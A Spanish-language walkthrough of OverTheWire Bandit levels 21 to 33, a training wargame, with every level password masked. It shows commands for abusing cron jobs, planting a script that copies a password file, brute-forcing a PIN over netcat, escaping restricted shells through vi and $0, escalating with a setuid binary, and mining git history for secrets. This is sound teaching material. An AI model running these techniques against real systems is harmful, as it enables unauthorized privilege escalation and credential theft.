---
title: "OverTheWire: Bandit (Niveles 21 al 33)"
categories: Ciberseguridad Wargames
tags: [OverTheWire, Bandit, Linux, Writeup, Red Team, CLI]
date: 2026-12-25
published: true
page_id: 35
---

{% assign _032_otw_leviathan = site.posts | where: "page_id", 32 | first %}
{% assign _033_otw_bandit_0_10 = site.posts | where: "page_id", 33 | first %}
{% assign _034_otw_bandit_11_20 = site.posts | where: "page_id", 34 | first %}

## 🏴‍☠️ OverTheWire — Bandit (Niveles 21 al 33)

Llegamos al último bloque de **OverTheWire: Bandit**. Tras dominar los fundamentos de consola en **<a href="{{ _033_otw_bandit_0_10.url }}">Bandit (Niveles 0 al 10)</a>** y las comunicaciones por red, compresión y binarios `setuid` en **<a href="{{ _034_otw_bandit_11_20.url }}">Bandit (Niveles 11 al 20)</a>**, estos niveles finales se enfocan en vectores muy habituales en auditorías reales: **tareas programadas (`cron`)**, **fuerza bruta por socket**, **escapes de *shells* restringidas** y **auditoría de repositorios Git** (historial, ramas, *tags* y *hooks*).

> **Nota sobre spoilers:** Las contraseñas reales de cada nivel se omiten o censuran (`********`) para centrar la guía en la metodología técnica, los escapes de entorno y el abuso de configuraciones en Linux.

### 📋 Ficha Técnica

| Atributo | Detalle | 
| ----- | ----- | 
| **Plataforma** | Linux (GNU/Linux CLI) | 
| **Dificultad** | 1 / 10 | 
| **Rango cubierto** | Niveles 21 → 33 (`bandit21` a `bandit33`) + Cierre | 
| **Servidor SSH** | `bandit.labs.overthewire.org` (Puerto `2220`) | 
| **Ruta de contraseñas** | `/etc/bandit_pass/banditX` | 
| **Enfoque** | `cron`, MD5, fuerza bruta TCP, escape de `more`/`vi`, Git y *Uppercase Shell* | 
| **Nota de laboratorio** | Trabajar en `/tmp` con subdirectorios propios (`mktemp -d`) para evitar colisiones | 

## Índice

* [Nivel 21 → 22](#nivel-21) — Tareas programadas (`cron`)
* [Nivel 22 → 23](#nivel-22) — Análisis de *scripts* y *hash* MD5
* [Nivel 23 → 24](#nivel-23) — Inyección de *script* en `cron`
* [Nivel 24 → 25](#nivel-24) — Fuerza bruta de PIN (4 dígitos) por TCP
* [Nivel 25 → 26 → 27](#nivel-25-26) — Escape de `more`/`vi` y binario `setuid` (`bandit27-do`)
* [Nivel 27 → 28](#nivel-27) — Clonación local de repositorio Git
* [Nivel 28 → 29](#nivel-28) — Auditoría del historial de *commits* en Git
* [Nivel 29 → 30](#nivel-29) — Exploración de ramas remotas en Git
* [Nivel 30 → 31](#nivel-30) — Inspección de etiquetas (*tags*) en Git
* [Nivel 31 → 32](#nivel-31) — Subida forzada (`git add -f`) y *pre-receive hook*
* [Nivel 32 → 33](#nivel-32) — Escape de *Uppercase Shell* con `$0`
* [Nivel 33 → 34](#nivel-33) — Cierre del *wargame*

<br>

---

<div id="nivel-21"></div>

## Nivel 21 → 22

**Objetivo del nivel:** Un programa se ejecuta automáticamente a intervalos regulares mediante `cron`, el planificador de tareas basado en tiempo. Revisa la configuración en `/etc/cron.d/` para ver qué comando se está ejecutando.

### 1. Conexión y Revisión de `/etc/cron.d/`

Al iniciar sesión como `bandit21`, listamos `/etc/cron.d/` con `ls -la` y localizamos `cronjob_bandit22` (con permisos de lectura para todos, `-rw-r--r--`):

```bash
❯ sshpass -p '********' ssh bandit21@bandit.labs.overthewire.org -p 2220
bandit21@bandit:~$ ls -la /etc/cron.d/
-rw-r--r--   1 root root   120 Oct 25 13:37 cronjob_bandit22
-rw-r--r--   1 root root   122 Oct 25 13:37 cronjob_bandit23
-rw-r--r--   1 root root   120 Oct 25 13:37 cronjob_bandit24
```

### 2. Inspección de la Tarea Programada y Lectura de la Contraseña

Leemos `/etc/cron.d/cronjob_bandit22` y observamos que `bandit22` ejecuta periódicamente `/usr/bin/cronjob_bandit22.sh` descartando salida estándar y errores (`&> /dev/null`). Al inspeccionar el *script*, vemos que asigna permisos `644` (`-rw-r--r--`) a `/tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv` y vuelca ahí la contraseña de `bandit22`:

```bash
bandit21@bandit:~$ cat /etc/cron.d/cronjob_bandit22
@reboot bandit22 /usr/bin/cronjob_bandit22.sh &> /dev/null
- * * * * bandit22 /usr/bin/cronjob_bandit22.sh &> /dev/null
bandit21@bandit:~$ cat /usr/bin/cronjob_bandit22.sh
#!/bin/bash
chmod 644 /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
cat /etc/bandit_pass/bandit22 > /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
```

Como el archivo en /tmp tiene permisos de lectura global (644), leemos directamente /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv con cat para obtener la credencial de bandit22:

```bash
bandit21@bandit:~$ cat /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
********
```

### 3. Lección del Nivel

Auditar `/etc/cron.d/` y los *scripts* referenciados suele revelar rutas legibles, permisos inseguros o lógica reutilizable para escalar privilegios.

<br>

---

<div id="nivel-22"></div>

## Nivel 22 → 23

**Objetivo del nivel:** Revisar la tarea programada en `/etc/cron.d/cronjob_bandit23` para descubrir dónde guarda la contraseña de `bandit23`.

### 1. Revisión de `/etc/cron.d/cronjob_bandit23`

Al iniciar sesión como `bandit22`, listamos `/etc/cron.d/` con `ls -la` y revisamos la configuración de `cronjob_bandit23`, donde el usuario `bandit23` ejecuta `/usr/bin/cronjob_bandit23.sh`:

```bash
bandit22@bandit:~$ cat /etc/cron.d/cronjob_bandit23
@reboot bandit23 /usr/bin/cronjob_bandit23.sh  &> /dev/null
- * * * * bandit23 /usr/bin/cronjob_bandit23.sh  &> /dev/null
```

### 2. Análisis del Script y Cálculo de la Ruta Destino

Inspeccionamos `/usr/bin/cronjob_bandit23.sh` y vemos que toma el usuario actual (`myname=$(whoami)`), genera un *hash* MD5 sobre la cadena `"I am user $myname" (md5sum | cut -d ' ' -f 1`) y escribe ahí la contraseña desde `/etc/bandit_pass/$myname`:

```bash
bandit22@bandit:~$ cat /usr/bin/cronjob_bandit23.sh
#!/bin/bash

myname=$(whoami)
mytarget=$(echo I am user $myname | md5sum | cut -d ' ' -f 1)

echo "Copying passwordfile /etc/bandit_pass/$myname to /tmp/$mytarget"

cat /etc/bandit_pass/$myname > /tmp/$mytarget
```

### 3. Cálculo del *hash* MD5 y Lectura de la Contraseña

Dado que la tarea corre como `bandit23`, replicamos el cálculo MD5 para `"I am user bandit23"` y leemos el archivo resultante en `/tmp`:

```bash
bandit22@bandit:~$ echo I am user bandit23 | md5sum | cut -d ' ' -f 1
8ca319486bfbbc3663ea0fbe81326349
bandit22@bandit:~$ cat /tmp/8ca319486bfbbc3663ea0fbe81326349
********
```

### 3. Lección del Nivel

Nombrar archivos temporales con un *hash* predecible (seguridad por oscuridad) no aporta seguridad cuando el algoritmo y los datos de entrada son visibles. El resultado puede ser reproducido por cualquier usuario que conozca la lógica.

<br>

---

<div id="nivel-23"></div>

## Nivel 23 → 24

**Objetivo del nivel:** Analizar `cronjob_bandit24` y crear un *shell script* propio que se ejecute en el contexto de `bandit24` (teniendo en cuenta que el archivo ejecutado se elimina tras correr).

### 1. Reconocimiento y Análisis del *cronjob*

En `/etc/cron.d/cronjob_bandit24` vemos que `bandit24` ejecuta `/usr/bin/cronjob_bandit24.sh` cada minuto. El *script* recorre `/var/spool/bandit24/foo` y, si un archivo regular pertenece a `bandit23`, lo ejecuta con `timeout -s 9 60` y luego lo borra:

```bash
bandit23@bandit:~$ cat /usr/bin/cronjob_bandit24.sh
#!/bin/bash

shopt -s nullglob

myname=$(whoami)

cd /var/spool/"$myname"/foo || exit 
echo "Executing and deleting all scripts in /var/spool/$myname/foo:"
for i in * .*;
do
    if [ "$i" != "." ] && [ "$i" != ".." ];
    then
        echo "Handling $i"
        owner="$(stat --format "%U" "./$i")"
        if [ "${owner}" = "bandit23" ] && [ -f "$i" ]; then
            timeout -s 9 60 "./$i"
        fi
        rm -rf "./$i"
    fi
done
```

### 2. Despliegue del *script* y monitoreo con `watch`

Creamos un directorio temporal con `mktemp -d`, otorgamos permisos `o+wx` para que `bandit24` pueda escribir en él y redactamos `script.sh` para copiar `/etc/bandit_pass/bandit24` a `bandit24_password.log` con lectura global (`chmod o+r`):

```bash
bandit23@bandit:~$ mktemp -d
/tmp/tmp.RjoF1uahnM
bandit23@bandit:~$ chmod o+wx /tmp/tmp.RjoF1uahnM
bandit23@bandit:~$ cd /tmp/tmp.RjoF1uahnM
# Creamos el Script
bandit23@bandit:/tmp/tmp.RjoF1uahnM$ cat << 'EOF' > script.sh
#!/bin/bash
cat /etc/bandit_pass/bandit24 > /tmp/tmp.RjoF1uahnM/bandit24_password.log
chmod o+r /tmp/tmp.RjoF1uahnM/bandit24_password.log
EOF
bandit23@bandit:/tmp/tmp.RjoF1uahnM$ chmod +x script.sh
bandit23@bandit:/tmp/tmp.RjoF1uahnM$ cp script.sh /var/spool/bandit24/foo
bandit23@bandit:/tmp/tmp.RjoF1uahnM$ watch -n 1 ls -la
```

El comando `watch -n 1 ls -la` reejecuta `ls -la` cada `1` segundo dentro de `/tmp/tmp.RjoF1uahnM` en pantalla completa, permitiendo observar en tiempo real el momento exacto en que `cron` dispara `cronjob_bandit24.sh`, ejecuta nuestro `script.sh` como `bandit24` (eliminando luego la copia de `/var/spool/bandit24/foo`) y crea `bandit24_password.log`. Una vez que aparece el archivo en la vista de `watch` (salimos con `Ctrl + C`), leemos su contenido:

```bash
bandit23@bandit:/tmp/tmp.RjoF1uahnM$ cat bandit24_password.log 
********
```

### 3. Lección del Nivel

Si una tarea privilegiada ejecuta archivos ubicados en un directorio donde otros usuarios pueden escribir, el contenido colocado allí puede ejecutarse con los privilegios del propietario del `cron`, siempre que el *script* no aplique controles adicionales.

<br>

---

<div id="nivel-24"></div>

## Nivel 24 → 25

**Objetivo del nivel:** Un demonio en `localhost:30002` entrega la contraseña de `bandit25` si recibe la contraseña de `bandit24` junto con un PIN numérico de `4` dígitos (`0000`–`9999`).

### 1. Ataque de Fuerza Bruta Sobre una Conexión TCP Persistente

Generamos las `10000` combinaciones con *brace expansion* (`{0000..9999}`) en un bucle `for`, enviando todo por una única tubería hacia `nc localhost 30002` y filtrando las últimas dos líneas con `tail -n 2`:

```bash
bandit24@bandit:~$ for PIN in {0000..9999}; do echo "******** $PIN"; done | nc localhost 30002 | tail -n 2
The password of user bandit25 is ********
```

### 2. Análisis del Mecanismo

Enviar todas las parejas `<password_bandit24> <PIN>` dentro del mismo flujo de entrada estándar hacia `nc localhost 30002` evita la latencia de establecer `10000` conexiones TCP independientes; el servicio local evalúa cada línea secuencialmente hasta dar con el PIN correcto y emite la contraseña de `bandit25`.

### 3. Lección del Nivel

Agrupar todos los intentos dentro de una sola conexión TCP evita la latencia de abrir `10000` *handshakes* independientes y resuelve el reto en segundos.

<br>

---

<div id="nivel-25-26"></div>

## Nivel 25 → 26 → 27

**Objetivo del nivel:** Escapar de la *shell* restringida de `bandit26` (que lanza `more` y cierra la sesión) y obtener la contraseña de `bandit27`.

### 1. Extracción de Clave Privada `bandit26.sshkey`

Al conectarnos a `bandit25` encontraremos una clave privada SSH de `bandit26`:

```bash
bandit25@bandit:~$ ls -la
total 40
drwxr-xr-x   2 root     root     4096 Oct 25 13:37 .
drwxr-xr-x 150 root     root     4096 Oct 25 13:40 ..
-rw-r-----   1 bandit25 bandit25   33 Oct 25 13:37 .bandit24.password
-rw-r-----   1 bandit25 bandit25  151 Oct 25 13:37 .banner
-rw-r--r--   1 root     root      220 Feb 13  2026 .bash_logout
-rw-r--r--   1 root     root     3851 Oct 25 13:21 .bashrc
-rw-r-----   1 bandit25 bandit25   66 Oct 25 13:37 .flag
-rw-r-----   1 bandit25 bandit25    4 Oct 25 13:37 .pin
-rw-r--r--   1 root     root      807 Feb 13  2026 .profile
-r--------   1 bandit25 bandit25 2602 Oct 25 13:37 bandit26.sshkey
bandit25@bandit:~$ cat bandit26.sshkey 
-----BEGIN OPENSSH PRIVATE KEY-----
********
-----END OPENSSH PRIVATE KEY-----
bandit25@bandit:~$ exit
logout
Connection to bandit.labs.overthewire.org closed.
```

Guardamos el contenido de `bandit26.sshkey` en un archivo en local y nos conectamos a `bandit26`.

### 2. Escape de `more` a `vi` y hacia `/bin/bash`

Al conectar con la clave privada `bandit26.key`, el servidor muestra el *banner* con `more` y cierra la sesión si cabe completo en pantalla:

```bash
❯ ssh -i bandit26.key bandit26@bandit.labs.overthewire.org -p 2220
```

Si reducimos la altura de la ventana de terminal para forzar la paginación (`--MORE--`):

1. Presionamos **`v`** para abrir el texto en el editor **`vi`**.
2. Presionamos `Esc` y luego `:` para entrar en modo comando.
3. Ejecutamos `:set shell=/bin/bash` y después `:shell` para obtener una consola interactiva de `bandit26`.
4. Al terminar, salimos de las *shells* con `exit` y de `vi` con `:q!`.

### 3. Explotación del Binario *setuid* `bandit27-do`

Dentro de la *shell* de `bandit26`, encontramos el binario `setuid` `bandit27-do` (`-rwsr-x---`, propietario `bandit27`). Ejecutamos `./bandit27-do bash -p` para elevar el EUID a `bandit27` y leer `/etc/bandit_pass/bandit27`:

```bash
bandit26@bandit:~$ ls -la
-rwsr-x---   1 bandit27 bandit26 14880 Oct 25 13:37 bandit27-do
-rw-r-----   1 bandit26 bandit26   258 Oct 25 13:37 text.txt
bandit26@bandit:~$ ./bandit27-do whoami
bandit27
bandit26@bandit:~$ ./bandit27-do bash -p
bash-5.3$ cat /etc/bandit_pass/bandit27
********
```

### 4. Lección del Nivel

Permitir paginadores o editores interactivos (`more`, `less`, `vi`) en entornos restringidos habilita un escape clásico (patrón GTFOBins) que, encadenado a un binario `setuid`, completa la escalada.

<br>

---

<div id="nivel-27"></div>

## Nivel 27 → 28

**Objetivo del nivel:** Existe un repositorio Git en `ssh://bandit27-git@bandit.labs.overthewire.org/home/bandit27-git/repo` a través del puerto `2220`. La contraseña del usuario `bandit27-git` es la misma que la del usuario `bandit27`. Desde tu máquina local (no en la máquina de OverTheWire), clona el repositorio y obtén la contraseña para el siguiente nivel.

### 1. Clonación Local

Desde la máquina local, clonamos el repositorio remoto por SSH en el puerto `2220` autenticándonos como `bandit27-git` con la contraseña de `bandit27`:

```bash
❯ git clone ssh://bandit27-git@bandit.labs.overthewire.org:2220/home/bandit27-git/repo
bandit27-git@bandit.labs.overthewire.org's password: ********
remote: Enumerating objects: 3, done.
remote: Counting objects: 100% (3/3), done.
remote: Compressing objects: 100% (2/2), done.
remote: Total 3 (delta 0), reused 0 (delta 0), pack-reused 0 (from 0)
Recibiendo objetos: 100% (3/3), listo.
```

### 2. Inspección del Repositorio y Obtención de la Contraseña
Renombramos el directorio clonado a `repo28`, accedemos a él, verificamos la presencia del directorio `.git` y el archivo `README` con `ls -la`, y leemos `README` para obtener la contraseña de `bandit28`:

```bash
❯ mv repo repo27 & cd repo27
❯ ls -la
drwxr-xr-x eny eny  20 B Fri Dec  4 01:37:04 2026 .
drwxr-xr-x eny eny 102 B Fri Dec  4 01:37:55 2026 ..
drwxr-xr-x eny eny 138 B Fri Dec  4 01:37:04 2026 .git
.rw-r--r-- eny eny  68 B Fri Dec  4 01:37:04 2026 README
❯ cat README
The password to the next level is: ********
```

### 3. Lección del Nivel

Los repositorios Git internos son una fuente frecuente de credenciales, configuraciones sensibles y pistas sobre la arquitectura del sistema.

<br>

---

<div id="nivel-28"></div>

## Nivel 28 → 29

**Objetivo del nivel:** Existe un repositorio Git en `ssh://bandit28-git@bandit.labs.overthewire.org/home/bandit28-git/repo` a través del puerto `2220`. La contraseña del usuario `bandit28-git` es la misma que la del usuario `bandit28`. Desde tu máquina local (no en la máquina de OverTheWire), clona el repositorio y obtén la contraseña para el siguiente nivel.

### 1. Clonación local e inspección inicial de `README.md`

Desde nuestra máquina local, clonamos el repositorio remoto vía SSH en el puerto `2220`, renombramos el directorio a `repo28` e inspeccionamos `README.md`. La contraseña aparece enmascarada con `xxxxxxxxxx`:

```bash
❯ git clone ssh://bandit28-git@bandit.labs.overthewire.org:2220/home/bandit28-git/repo
Clonando en 'repo'...
...
bandit28-git@bandit.labs.overthewire.org's password: ********
...
❯ mv repo repo28 & cd repo28
❯ ls -la
❯ cat README.md
   1   │ # Bandit Notes
   2   │ Some notes for level29 of bandit.
   3   │ 
   4   │ ## credentials
   5   │ 
   6   │ - username: bandit29
   7   │ - password: xxxxxxxxxx
```

### 2. Auditoría del historial de Git (`git log` y `git show`)

Aunque el archivo actual oculta la contraseña, el historial de Git conserva los objetos y *diffs* de *commits* anteriores. Revisamos la bitácora con `git log` y localizamos el *commit* `801b85fdfda35a72bed5cf6fad21fce92d76dcc9` (`fix info leak`), donde se sobrescribió la credencial:

```bash
❯ git log
commit 801b85fdfda35a72bed5cf6fad21fce92d76dcc9 (HEAD -> master, origin/master, origin/HEAD)
Author: Morla Porla <morla@overthewire.org>
Date:   Sun Oct 25 13:37:24 2026 +0000

    fix info leak
...
```

Ejecutamos `git show 801b85fd` para inspeccionar el *diff* exacto de ese *commit* y extraer el valor anterior de `password` antes de ser reemplazado por `xxxxxxxxxx`:

```bash
❯ git show 801b85fd
...
diff --git a/README.md b/README.md
index 42331d9..5c6457b 100644
--- a/README.md
+++ b/README.md
@@ -4,5,5 @@ Some notes for level29 of bandit.
 ## credentials
 
- username: bandit29
-- password: ********
+- password: xxxxxxxxxx
```

### 3. Lección del Nivel

Sobrescribir o censurar un secreto en un *commit* nuevo no lo elimina del historial de Git; la credencial debe rotarse y purgarse del árbol.

<br>

---

<div id="nivel-29"></div>

## Nivel 29 → 30

**Objetivo del nivel:** Existe un repositorio Git en `ssh://bandit29-git@bandit.labs.overthewire.org/home/bandit29-git/repo` a través del puerto `2220`. La contraseña del usuario `bandit29-git` es la misma que la del usuario `bandit29`. Desde tu máquina local (no en la máquina de OverTheWire), clona el repositorio y obtén la contraseña para el siguiente nivel.

### 1. Clonación Local e Inspección en la Rama `master`

Desde nuestra máquina local, clonamos el repositorio remoto vía SSH en el puerto `2220`, renombramos el directorio a `repo29` e inspeccionamos `README.md`. En la rama principal (`master`), el campo `password` muestra el mensaje `<no passwords in production!>` y el historial de `master` solo refleja ajustes sobre el nombre de usuario:

```bash
❯ git clone ssh://bandit29-git@bandit.labs.overthewire.org:2220/home/bandit29-git/repo
Clonando en 'repo'...
...
bandit29-git@bandit.labs.overthewire.org's password: ********
...
❯ mv repo repo29 & cd repo29
❯ ls -la
❯ cat README.md
   1   │ # Bandit Notes
   2   │ Some notes for bandit30 of bandit.
   3   │ 
   4   │ ## credentials
   5   │ 
   6   │ - username: bandit30
   7   │ - password: <no passwords in production!>
```

```bash
❯ git log
commit 9be4958108e5abc1e37562694a53259b1015271e (HEAD -> master, origin/master, origin/HEAD)
Author: Ben Dover <noone@overthewire.org>
Date:   Sun Oct 25 13:37:25 2026 +0000

    fix username
...
❯ git show 9be49581
...
diff --git a/README.md b/README.md
index 2da2f39..1af21d3 100644
--- a/README.md
+++ b/README.md
@@ -3,6 +3,6 @@ Some notes for bandit30 of bandit.
 
 ## credentials
 
-- username: bandit29
+- username: bandit30
- password: <no passwords in production!>
```

### 2. Exploración de Ramas Remotas y Obtención de la Contraseña en `dev`

Listamos todas las ramas locales y remotas con `git branch -a` y descubrimos las ramas remotas `remotes/origin/dev` y `remotes/origin/sploits-dev`. Cambiamos a `dev` con `git checkout dev`, revisamos su historial con `git log` y leemos `README.md` para encontrar la contraseña de `bandit30`:

```bash
❯ git branch -a
- master
  remotes/origin/HEAD -> origin/master
  remotes/origin/dev
  remotes/origin/master
  remotes/origin/sploits-dev
❯ git checkout dev
Rama 'dev' configurada para hacer seguimiento a la rama remota 'dev' de 'origin'.
Cambiado a nueva rama 'dev'
❯ git log
commit 8ec20d1b06a44f0273bc6f1871f3ce73d569fed0 (HEAD -> dev, origin/dev)
Author: Morla Porla <morla@overthewire.org>
Date:   Sun Oct 25 13:37:26 2026 +0000

    add data needed for development
...
❯ cat README.md
   1   │ # Bandit Notes
   2   │ Some notes for bandit30 of bandit.
   3   │ 
   4   │ ## credentials
   5   │ 
   6   │ - username: bandit30
   7   │ - password: ********
```

### 3. Lección del Nivel

Auditar un repositorio exige revisar todas las ramas (`git branch -a`), no únicamente `main` o `master`.

<br>

---

<div id="nivel-30"></div>

## Nivel 30 → 31

**Objetivo del nivel:** Existe un repositorio Git en `ssh://bandit30-git@bandit.labs.overthewire.org/home/bandit30-git/repo` a través del puerto `2220`. La contraseña del usuario `bandit30-git` es la misma que la del usuario `bandit30`. Desde tu máquina local (no en la máquina de OverTheWire), clona el repositorio y obtén la contraseña para el siguiente nivel.

### 1. Clonación Local e Inspección Inicial del Repositorio

Desde nuestra máquina local, clonamos el repositorio remoto vía SSH en el puerto `2220`, renombramos el directorio a `repo30` e inspeccionamos `README.md`, que solo contiene un mensaje de señuelo (`just an epmty file... muahaha`):

```bash
❯ git clone ssh://bandit30-git@bandit.labs.overthewire.org:2220/home/bandit30-git/repo
Clonando en 'repo'...
...
bandit30-git@bandit.labs.overthewire.org's password: ********
...
❯ mv repo repo30 & cd repo30
❯ ls -la
❯ cat README.md
   1   │ just an epmty file... muahaha
```

### 2. Inspección de Etiquetas de Git (`git tag` y `git show`)

Tras revisar la estructura habitual sin hallar la credencial en el árbol de trabajo directo, listamos las etiquetas (*tags*) del repositorio con `git tag` y localizamos la etiqueta `secret`. Al inspeccionar el objeto referenciado por ella con `git show secret`, obtenemos la contraseña de `bandit31`:

```bash
❯ git tag
secret
❯ git show secret
********
```

### 3. Lección del Nivel

Los *tags* de Git pueden apuntar a objetos y metadatos que no aparecen en una lectura habitual del árbol de trabajo ni de `git log`.

<br>

---

<div id="nivel-31"></div>

## Nivel 31 → 32

**Objetivo del nivel:** Existe un repositorio Git en `ssh://bandit31-git@bandit.labs.overthewire.org/home/bandit31-git/repo` a través del puerto `2220`. La contraseña del usuario `bandit31-git` es la misma que la del usuario `bandit31`. Desde tu máquina local (no en la máquina de OverTheWire), clona el repositorio y obtén la contraseña para el siguiente nivel.

### 1. Clonación local e inspección de instrucciones en `README.md`

Desde nuestra máquina local, clonamos el repositorio remoto vía SSH en el puerto `2220`, renombramos el directorio a `repo31` e inspeccionamos `README.md`. El archivo indica crear y enviar un archivo llamado `key.txt` con el contenido `'May I come in?'` en la rama `master`:

```bash
❯ git clone ssh://bandit31-git@bandit.labs.overthewire.org:2220/home/bandit31-git/repo
Clonando en 'repo'...
...
bandit31-git@bandit.labs.overthewire.org's password: ********
...
❯ mv repo repo31 & cd repo31
❯ ls -la
❯ cat README.md
   1   │ This time your task is to push a file to the remote repository.
   2   │ 
   3   │ Details:
   4   │     File name: key.txt
   5   │     Content: 'May I come in?'
   6   │     Branch: master
```

### 2. Preparación de `key.txt`, *commit* y *push* hacia `origin master`

Creamos `key.txt` con el contenido `May I come in?` y usamos `git add -f key.txt` para forzar su inclusión en el *staging area* (en caso de que `.gitignore` excluya archivos `*.txt` o similares). Configuramos `user.name` y `user.email` en el repositorio local, confirmamos los cambios con `git commit` y ejecutamos `git push -u origin master`:

```bash
❯ nano key.txt
❯ cat key.txt
   1   │ May I come in?
❯ git branch
- master
❯ git add -f key.txt
❯ git status
En la rama master
Tu rama está actualizada con 'origin/master'.

Cambios a ser confirmados:
  (usa "git restore --staged <archivo>..." para sacar del área de stage)
	nuevo archivo:  key.txt
```

Paso Extra: simulamos ser el mismo Author de los commits (Author: Ben Dover <noone@overthewire.org>)

```bash
❯ git log
commit a66084e2396938729356e651c5be42f9d172e645 (HEAD -> master, origin/master, origin/HEAD)
Author: Ben Dover <noone@overthewire.org>
Date:   Sun Oct 25 13:37:30 2026 +0000

    initial commit
...
❯ git config user.name "Ben Dover"
❯ git config user.email "noone@overthewire.org"
```

Subimos los cambios:

```bash
❯ git commit -m "May I come in?"
[master f09df48] May I come in?
 1 file changed, 1 insertion(+)
 create mode 100644 key.txt
❯ git push -u origin master
...
bandit31-git@bandit.labs.overthewire.org's password: ********
...
remote: ### Attempting to validate files... ####
remote: 
remote: .oOo.oOo.oOo.oOo.oOo.oOo.oOo.oOo.oOo.oOo.
remote: 
remote: Well done! Here is the password for the next level:
remote: ******** 
remote: 
remote: .oOo.oOo.oOo.oOo.oOo.oOo.oOo.oOo.oOo.oOo.
remote: 
To ssh://bandit.labs.overthewire.org:2220/home/bandit31-git/repo
 ! [remote rejected] master -> master (pre-receive hook declined)
error: falló el push de algunas referencias a 'ssh://bandit.labs.overthewire.org:2220/home/bandit31-git/repo'
```

### 3. Análisis del *pre-receive hook*

Al recibir el *push*, el *hook* del lado del servidor valida `key.txt` y su contenido en la rama `master`, imprime en la salida remota la contraseña de `bandit32` y luego rechaza la referencia (`pre-receive hook declined`) para mantener intacto el repositorio del nivel.

### 4. Lección del Nivel

`.gitignore` es solo una regla local de comodidad, no un control de seguridad (`git add -f` la omite). El *pre-receive hook* remoto valida el archivo, imprime la contraseña y rechaza el *push* para preservar intacto el reto.

<br>

---

<div id="nivel-32"></div>

## Bandit Nivel 32 → 33

**Objetivo del nivel:** Escapar de la *Uppercase Shell* (`uppershell`) para obtener una consola normal y leer `/etc/bandit_pass/bandit33`.

## 1. Conexión y Diagnóstico del *Uppercase Shell*

Al iniciar sesión como `bandit32`, nos recibe un entorno restringido (`WELCOME TO THE UPPERCASE SHELL`) que convierte toda entrada alfabética a mayúsculas antes de pasarla a `sh`, provocando que comandos estándar como `whoami` o `/bin/bash` fallen al buscar `WHOAMI` o `/BIN/BASH`:

```bash
sshpass -p '********' ssh bandit32@bandit.labs.overthewire.org -p 2220
WELCOME TO THE UPPERCASE SHELL
>> whoami
sh: 1: WHOAMI: Permission denied
>> /bin/bash
sh: 1: /BIN/BASH: not found
```

### 2. Escape Mediante el Parámetro Especial `$0` y Obtención de la Contraseña

Dado que el filtro transforma letras a mayúsculas y deja símbolos sin modificar, enviamos `$0`, un parámetro especial de la shell cuyo valor suele ser el nombre o la ruta del intérprete en ejecución. Al expandirse, puede iniciar otra instancia de `sh` y permitir leer `/etc/bandit_pass/bandit33` con los privilegios del usuario de ese proceso:

```bash
>> $0
$ whoami
bandit33
$ cat /etc/bandit_pass/bandit33
********
```

### 3. Lección del Nivel

Los filtros basados únicamente en transformación de caracteres suelen fallar frente a expansiones de parámetros y variables especiales del intérprete (`$0`, `$_`, etc.).

<br>

---

<div id="nivel-33"></div>

## Bandit Nivel 33 → 34

**Objetivo del nivel:** Confirmar el cierre del *wargame* en `bandit33`.

### 1. Lectura de `README.txt` y cierre de Bandit

Al conectarnos como `bandit33`, encontramos `README.txt` (`430` bytes, `-rw-------`) confirmando que es el último nivel disponible del *wargame*:

```bash
❯ sshpass -p '********' ssh bandit33@bandit.labs.overthewire.org -p 2220
bandit33@bandit:~$ ls -la
-rw-------   1 bandit33 bandit33  430 Oct 25 13:37 README.txt
bandit33@bandit:~$ cat README.txt
Congratulations on solving the last level of this game!

At this moment, there are no more levels to play in this game. However, we are constantly working
on new levels and will most likely expand this game with more levels soon.
Keep an eye out for an announcement on our usual communication channels!
In the meantime, you could play some of our other wargames.
```

<br>

---

## Resumen rápido y cierre de la serie

| Patrón / Herramienta | Uso principal | 
| :--- | :--- | 
| `/etc/cron.d/` + `md5sum` | Inspección y abuso de tareas programadas | 
| `for ... \| nc` | Fuerza bruta eficiente sobre una sola conexión TCP | 
| `more` → `v` → `:shell` | Escape de *shell* restringida vía paginador/editor | 
| `git log` / `branch -a` / `tag` | Auditoría completa de secretos en repositorios | 
| `git add -f` | Evitar restricciones locales de `.gitignore` | 
| `$0` | Escape de *Uppercase Shell* hacia `/bin/sh` | 

Con **Bandit (Niveles 0 → 33)** y **<a href="{{ _032_otw_leviathan.url }}">Leviathan (Niveles 0 → 7)</a>** documentados, ya tienes cubierta la base esencial de CLI, análisis dinámico, ingeniería inversa con `gdb`, privilegios `setuid`, `cron` y Git.
